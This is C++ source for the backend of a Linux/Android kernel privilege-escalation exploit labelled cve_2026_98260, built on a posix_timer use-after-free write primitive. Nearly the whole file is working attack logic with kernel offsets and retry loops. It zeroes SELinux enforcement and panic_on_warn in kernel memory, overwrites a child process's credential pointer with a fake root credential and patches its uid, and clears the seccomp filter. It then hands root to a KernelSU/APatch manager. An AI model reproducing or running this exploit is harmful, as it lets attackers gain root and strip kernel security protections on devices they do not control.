/*
 * LSPrivilege — cve_2026_98260 backend procedure.
 *
 * W1 disables SELinux with the byte-fix write (selinux_state - 7), W1b makes
 * the self-parent erase producible, W2 points the child's task->cred at the
 * reclaimed fake credential, and W3 clears the seccomp filter when one exists.
 * The handoff (cmd byte 'G') stays in the root_child frontend.
 */

#include "session/backend/cve_2026_98260_backend.hpp"

#include "session/backend/retry_stage.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/runtime_struct_offsets.h"
#include "kernel/target.h"
#include "kernel/target_constants.hpp"
#include "profile/accessors.hpp"
#include "route/posix_timer_core.h"
#include "route/posix_timer_route.h"
#include "route/route_policy.hpp"
#include "session/handoff_probe.hpp"
#include "session/manager_handoff.hpp"
#include "session/runtime_config.h"
#include "session/victim_process.hpp"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"

#include <unistd.h>

#include <cstdint>
#include <cstdio>
#include <sys/utsname.h>
#include <string>
#include <sys/stat.h>

namespace lsprivilege::session::backend {
    namespace {
        uint64_t image_address(uint64_t offset) noexcept {
            return static_cast<uint64_t>(kernel::KIMAGE_TEXT_BASE) + offset;
        }

        bool write_stage(const ExploitSession &session, uintptr_t target, int32_t mode,
                         const char *desc) {
            const memory::WriteRequest request =
                    memory::WriteRequest::make(target, static_cast<memory::WriteMode>(mode), 1);
            return Cve2026_98260Policy::template attack_write<route::PosixTimerPolicy>(
                    const_cast<ExploitSession &>(session), request, desc);
        }

        int read_panic_on_warn() {
            FILE *file = fopen("/proc/sys/kernel/panic_on_warn", "r");
            int value = -1;
            if (file) {
                if (fscanf(file, "%d", &value) != 1) value = -1;
                fclose(file);
            }
            return value;
        }

        /* Diagnostic clock: the parked child stamps its uid samples with the
         * same CLOCK_MONOTONIC, so its log lines can be ordered against ours. */
        unsigned long long now_ms() {
            struct timespec ts {};
            clock_gettime(CLOCK_MONOTONIC, &ts);
            return static_cast<unsigned long long>(ts.tv_sec) * 1000ULL +
                   static_cast<unsigned long long>(ts.tv_nsec) / 1000000ULL;
        }

        StageResult w1(ExploitSession &session) {
            if (attack::check_selinux_off()) {
                pr_success("SELinux already permissive\n");
                return StageResult::Continue;
            }
            const uint64_t enforcing_image =
                    image_address(session.profile.values()->offsets.selinux_enforcing);
            /* The core reports the KASLR slide measured from the trace event;
             * the text/data mapping needs no physical translation. */
            const uint64_t enforcing_runtime = enforcing_image + ptimer_slide();
            /* The core stores eight zero bytes; aiming seven bytes before the
             * state keeps `initialized` (offset 1) intact. */
            const uintptr_t target = static_cast<uintptr_t>(enforcing_runtime - 7);
            const RetryPolicy policy{
                .attempts = session.profile.w1_attempts(),
                .settle_usec = session.profile.w1_settle_us(),
                .failure_reason = "write failed",
            };
            if (retry_stage(
                        policy, "W1: SELinux byte fix",
                        [&](uint32_t) {
                            return write_stage(
                                    session, target,
                                    static_cast<int32_t>(memory::WriteMode::Zero),
                                    "W1: SELinux");
                        },
                        [&] { return victim::verify_selinux_stage(nullptr); })) {
                return StageResult::Continue;
            }
            pr_warning("W1: SELinux byte fix failed\n");
            return StageResult::Failed;
        }

        StageResult w1b(ExploitSession &session) {
            const profile::RouteGeometry &geometry = session.profile.values()->geometry;
            if (!geometry.ptimer_panic_on_warn) return StageResult::Continue;
            const int32_t panic_on_warn = read_panic_on_warn();
            if (panic_on_warn <= 0) {
                pr_info("W1b: panic_on_warn=%d, no write\n", panic_on_warn);
                return StageResult::Continue;
            }
            const uint64_t target =
                    image_address(*geometry.ptimer_panic_on_warn) + ptimer_slide();
            const RetryPolicy policy{
                .attempts = 3,
                .failure_reason = "write failed",
            };
            if (retry_stage(
                        policy, "W1b: panic_on_warn zero",
                        [&](uint32_t) {
                            return write_stage(
                                    session, static_cast<uintptr_t>(target),
                                    static_cast<int32_t>(memory::WriteMode::Zero),
                                    "W1b: panic_on_warn");
                        },
                        [&] { return read_panic_on_warn() == 0; })) {
                pr_success("W1b: panic_on_warn cleared\n");
                return StageResult::Continue;
            }
            /* A self-parent erase takes RB_EMPTY_NODE; never continue blind. */
            pr_error("W1b: panic_on_warn still set; refusing W2\n");
            return StageResult::Failed;
        }

        /* 6.1 keeps cred->usage 32-bit, so uid is at cred+4; 6.6 moved it to
         * cred+8.  rb_erase leaves the target pointer in the gid word, and the
         * follow-up zero write must clear the uid/gid word where it really is. */
        uint64_t cred_uid_word_offset() {
            struct utsname u {};
            int major = 0, minor = 0;
            if (uname(&u) == 0 && std::sscanf(u.release, "%d.%d", &major, &minor) == 2 &&
                (major < 6 || (major == 6 && minor < 6))) {
                return 4;
            }
            return 8;
        }

        StageResult w2(ExploitSession &session, VictimChain &chain, uint64_t &task_out) {
            struct ptimer_config config{};
            if (!route::posix_timer_build_config(session.profile, session.addresses,
                                                 &config)) {
                pr_error("W2: posix_timer geometry is incomplete\n");
                return StageResult::Failed;
            }
            pid_t child = -1;
            uint64_t task = 0, cred = 0;
            int32_t cmd_write = -1, uid_read = -1;
            config.slide = ptimer_slide();
            const std::optional<session::ManagerTarget> manager =
                    session::resolve_manager_target();
            const std::optional<std::string> handoff =
                    manager ? session::manager_late_load_command(*manager) : std::nullopt;
            if (!manager || !handoff) {
                pr_error("W2: root manager handoff is unavailable\n");
                return StageResult::Failed;
            }
            bool spawned = false;
            for (uint32_t attempt = 1; attempt <= 4 && !spawned; attempt++) {
                spawned = ptimer_spawn_child(&config, handoff->c_str(), &child, &task,
                                             &cred, &cmd_write, &uid_read) == 0;
                if (!spawned) pr_warning("W2: child spawn attempt %u/4 failed\n", attempt);
            }
            if (!spawned) {
                pr_error("W2: child spawn/leak failed\n");
                return StageResult::Failed;
            }
            victim::VictimContext &pipes = session.victim;
            pipes.cmd_write.reset(cmd_write);
            pipes.uid_read.reset(uid_read);
            pipes.set_child(child);
            chain.child_alive = 1;
            task_out = task;

            const uintptr_t target = static_cast<uintptr_t>(
                    task + profile::task_cred_off());
            victim::w2_stage_context context = {.pipes = pipes};
            const uint32_t budget = session.profile.w2_attempts();
            const uint32_t settle = static_cast<uint32_t>(session.profile.w2_settle_us());
            /* rb_erase fires the write when the kernel finally reaps the stale
             * node, which can be seconds after run_plant gave up: a failed
             * write_stage may still have installed the fake cred.  The child's
             * ids are the only oracle that survives the cred swap, and the uid
             * it reports is the high half of the node address, which ties a
             * live fake cred back to the plant that produced it. */
            /* The child inherits our uid, which is only 2000 when the exploit
             * runs from adb shell or Shizuku. */
            uint32_t base_uid = 0;
            bool have_base = false;
            int silent = 0;
            auto read_ids = [&](uint32_t ids[4]) {
                if (!victim::probe_child_ids(&context, ids)) {
                    silent++;
                    return false;
                }
                silent = 0;
                if (!have_base) {
                    base_uid = ids[0];
                    have_base = true;
                }
                return true;
            };
            /* Only the high half of the cred address survives the pc write, so
             * every candidate in the same 4 GiB window matches.  Try them
             * newest first and remember the ones that did not take: retrying a
             * wrong address burns a whole plant and is a blind 8-byte store. */
            unsigned long long tried[64] = {};
            int tried_n = 0;
            uint32_t tried_uid = 0;
            auto repair_uid = [&](uint32_t uid) {
                if (uid != tried_uid) {
                    tried_uid = uid;
                    tried_n = 0;
                }
                unsigned long long cands[64] = {};
                const int total = ptimer_candidates(cands, 64);
                int pick = -1, matching = 0;
                for (int i = total - 1; i >= 0; i--) {
                    if (static_cast<uint32_t>(cands[i] >> 32) != uid) continue;
                    matching++;
                    bool seen = false;
                    for (int t = 0; t < tried_n; t++) {
                        if (tried[t] == cands[i]) {
                            seen = true;
                            break;
                        }
                    }
                    if (!seen) {
                        pick = i;
                        break;
                    }
                }
                if (pick < 0) {
                    /* Every candidate of this cred has been probed once; a new
                     * landing may have replaced the cred, so start over. */
                    if (matching > 0) tried_n = 0;
                    return false;
                }
                pr_info("[t=%llums] W2 repair node=%#llx uid=%#x (%d matches)\n", now_ms(),
                        static_cast<unsigned long long>(cands[pick]),
                        static_cast<unsigned>(uid), matching);
                /* Count the attempt either way: a plant that never lands must
                 * not starve the candidates behind it. */
                if (tried_n < 64) tried[tried_n++] = cands[pick];
                if (!write_stage(session,
                                 static_cast<uintptr_t>(
                                         cands[pick] + cred_uid_word_offset()),
                                 static_cast<int32_t>(memory::WriteMode::Zero),
                                 "W2: fake uid")) {
                    return false;
                }
                usleep(settle);
                uint32_t after[4] = {};
                return read_ids(after) && after[0] == 0;
            };
            bool rooted = false;
            for (uint32_t round = 1; round <= budget && !rooted; round++) {
                uint32_t ids[4] = {};
                if (read_ids(ids)) {
                    if (ids[0] == 0) {
                        rooted = true;
                        break;
                    }
                    if (ids[0] != base_uid && repair_uid(ids[0])) {
                        rooted = true;
                        break;
                    }
                }
                if (silent >= 3) {
                    pr_error("W2: child stopped answering; aborting\n");
                    pr_error("W2: fake cred write did not verify; child left parked\n");
                    return StageResult::Failed;
                }
                pr_info("[t=%llums] W2 fake cred round %u/%u\n", now_ms(), round, budget);
                (void)write_stage(session, target,
                                  static_cast<int32_t>(memory::WriteMode::Credential),
                                  "W2: fake cred");
                /* The landing shows up late, so keep watching the child and
                 * repair the moment the fake cred is visible. */
                for (int32_t i = 0; i < 6 && !rooted; i++) {
                    usleep(200 * 1000);
                    uint32_t seen[4] = {};
                    if (!read_ids(seen)) {
                        if (silent >= 3) break;
                        continue;
                    }
                    if (seen[0] == 0) {
                        rooted = true;
                    } else if (seen[0] != base_uid) {
                        rooted = repair_uid(seen[0]);
                    }
                }
            }
            if (rooted) {
                chain.ever_rooted = 1;
                /* The reclaimed pages carry stale timerqueue nodes; a keeper
                 * process must hold them after this process exits. */
                if (ptimer_retain_pages() != 0) {
                    pr_warning("W2: page keeper failed to start\n");
                }
                return StageResult::Continue;
            }
            /* A planted page cannot be reaped; leave the child parked and let
             * the process end dirty. */
            pr_warning("W2: fake cred write did not verify; child left parked\n");
            return StageResult::Failed;
        }

        StageResult w3(ExploitSession &session, VictimChain &chain,
                       const uint64_t task) {
            if (!attack::process_has_seccomp()) {
                pr_success("no seccomp filter; skipping W3\n");
                chain.seccomp_ok = 1;
                return StageResult::Continue;
            }
            victim::w2_stage_context context = {.pipes = session.victim};
            const uintptr_t flags_target = static_cast<uintptr_t>(
                    task + kernel::TASK_THREAD_INFO_FLAGS_OFF);
            const uintptr_t mode_target = static_cast<uintptr_t>(
                    task + profile::task_seccomp_off());
            const RetryPolicy policy{
                .attempts = session.profile.w3_attempts(),
                .settle_usec = session.profile.w3_settle_us(),
                .failure_reason = "write failed",
            };
            if (retry_stage(
                        policy, "W3: TIF_SECCOMP",
                        [&](uint32_t) {
                            if (!write_stage(
                                        session, flags_target,
                                        static_cast<int32_t>(memory::WriteMode::Zero),
                                        "W3: TIF_SECCOMP")) {
                                return false;
                            }
                            usleep(session.profile.w3_settle_us());
                            return write_stage(
                                    session, mode_target,
                                    static_cast<int32_t>(memory::WriteMode::Zero),
                                    "W3: seccomp mode");
                        },
                        [&] { return victim::verify_seccomp_probe_stage(&context); })) {
                chain.seccomp_ok = 1;
                return StageResult::Continue;
            }
            pr_warning("W3: seccomp clear failed; late-load may stay blocked\n");
            return StageResult::Continue;
        }
    } // namespace

    StageResult Cve2026_98260Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded,
                                               const char *debug_dir,
                                               bool force_attack) {
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        route::reserve_standard_io();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            throw FatalError{};
        }
        if (debug_dir && debug_dir[0])
            config::runtime_config_snapshot().debug_dir = debug_dir;
        if (!session.profile.loaded())
            attack::install_profile(decoded);
        if (!force_attack && ksu_root_owned()) {
            pr_warning("%s already has root; skipping exploit\n",
                       config::runtime_config_snapshot().is_apatch() ? "APatch" : "KernelSU");
            return StageResult::Done;
        }
        attack::apply_iomem_cache();
        support::log_startup_context();
        support::init_p0_profile();
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        pr_info("main thread running on cpu=%d\n", sched_getcpu());
        attack::timer_reset();
        attack::timer_mark("exploit start");
        if (!route::posix_timer_geometry_valid(session.profile)) {
            pr_error("posix_timer_uaf geometry is incomplete\n");
            throw FatalError{};
        }
        struct ptimer_config config{};
        if (!route::posix_timer_build_config(session.profile, session.addresses,
                                             &config) ||
            ptimer_setup(&config) != 0) {
            pr_error("posix_timer setup failed\n");
            return StageResult::Failed;
        }
        pr_info("ptimer cfg site=%#llx static=%#llx alloc=%u/%u/%u task=%u "
                "root_user=%#llx user_ns=%#llx ucounts=%#llx groups=%#llx\n",
                static_cast<unsigned long long>(config.timer_site_low21),
                static_cast<unsigned long long>(config.timer_site_static),
                config.timer_alloc_size, config.cred_req_size,
                config.cred_alloc_size, config.task_alloc_size,
                static_cast<unsigned long long>(config.root_user_off),
                static_cast<unsigned long long>(config.init_user_ns_off),
                static_cast<unsigned long long>(config.init_ucounts_off),
                static_cast<unsigned long long>(config.init_groups_off));
        return StageResult::Continue;
    }

    template <class Middleware>
    Status Cve2026_98260Policy::attack_write(ExploitSession &session,
                                             const memory::WriteRequest &request,
                                             const char *desc) {
        (void)session;
        pr_info("=== %s === target=0x%016zx mode=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode));
        /* The 98260 write lands through the timerqueue erase, so it accepts
         * kernel image addresses (text/data mapping) as well as the direct
         * map. Anything outside both windows is refused. */
        bool allowed = attack::in_direct_map(request.target) != 0;
        if (!allowed) {
            const uint64_t image_base =
                    static_cast<uint64_t>(kernel::KIMAGE_TEXT_BASE) + ptimer_slide();
            const uint64_t target = static_cast<uint64_t>(request.target);
            allowed = target >= image_base && target < image_base + 0x40000000ULL;
        }
        if (!allowed) {
            pr_warning("  target is outside the kernel image and direct map, not writing\n");
            return 0;
        }
        const route::RouteStatus status = Middleware::run(&request);
        if (status.code != route::ROUTE_OK) {
            pr_warning("  posix_timer route did not produce a write (code=%d)\n",
                       static_cast<int32_t>(status.code));
            return 0;
        }
        return 1;
    }

    template <class Middleware>
    StageResult Cve2026_98260Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir, bool force_attack,
                                         VictimChain &chain) {
        switch (run_setup(session, decoded, debug_dir, force_attack)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        switch (w1(session)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        switch (w1b(session)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        uint64_t task = 0;
        switch (w2(session, chain, task)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        switch (w3(session, chain, task)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        return StageResult::Continue;
    }

    template Status Cve2026_98260Policy::attack_write<route::PosixTimerPolicy>(
            ExploitSession &, const memory::WriteRequest &, const char *);
    template StageResult Cve2026_98260Policy::run<route::PosixTimerPolicy>(
            ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);
} // namespace lsprivilege::session::backend
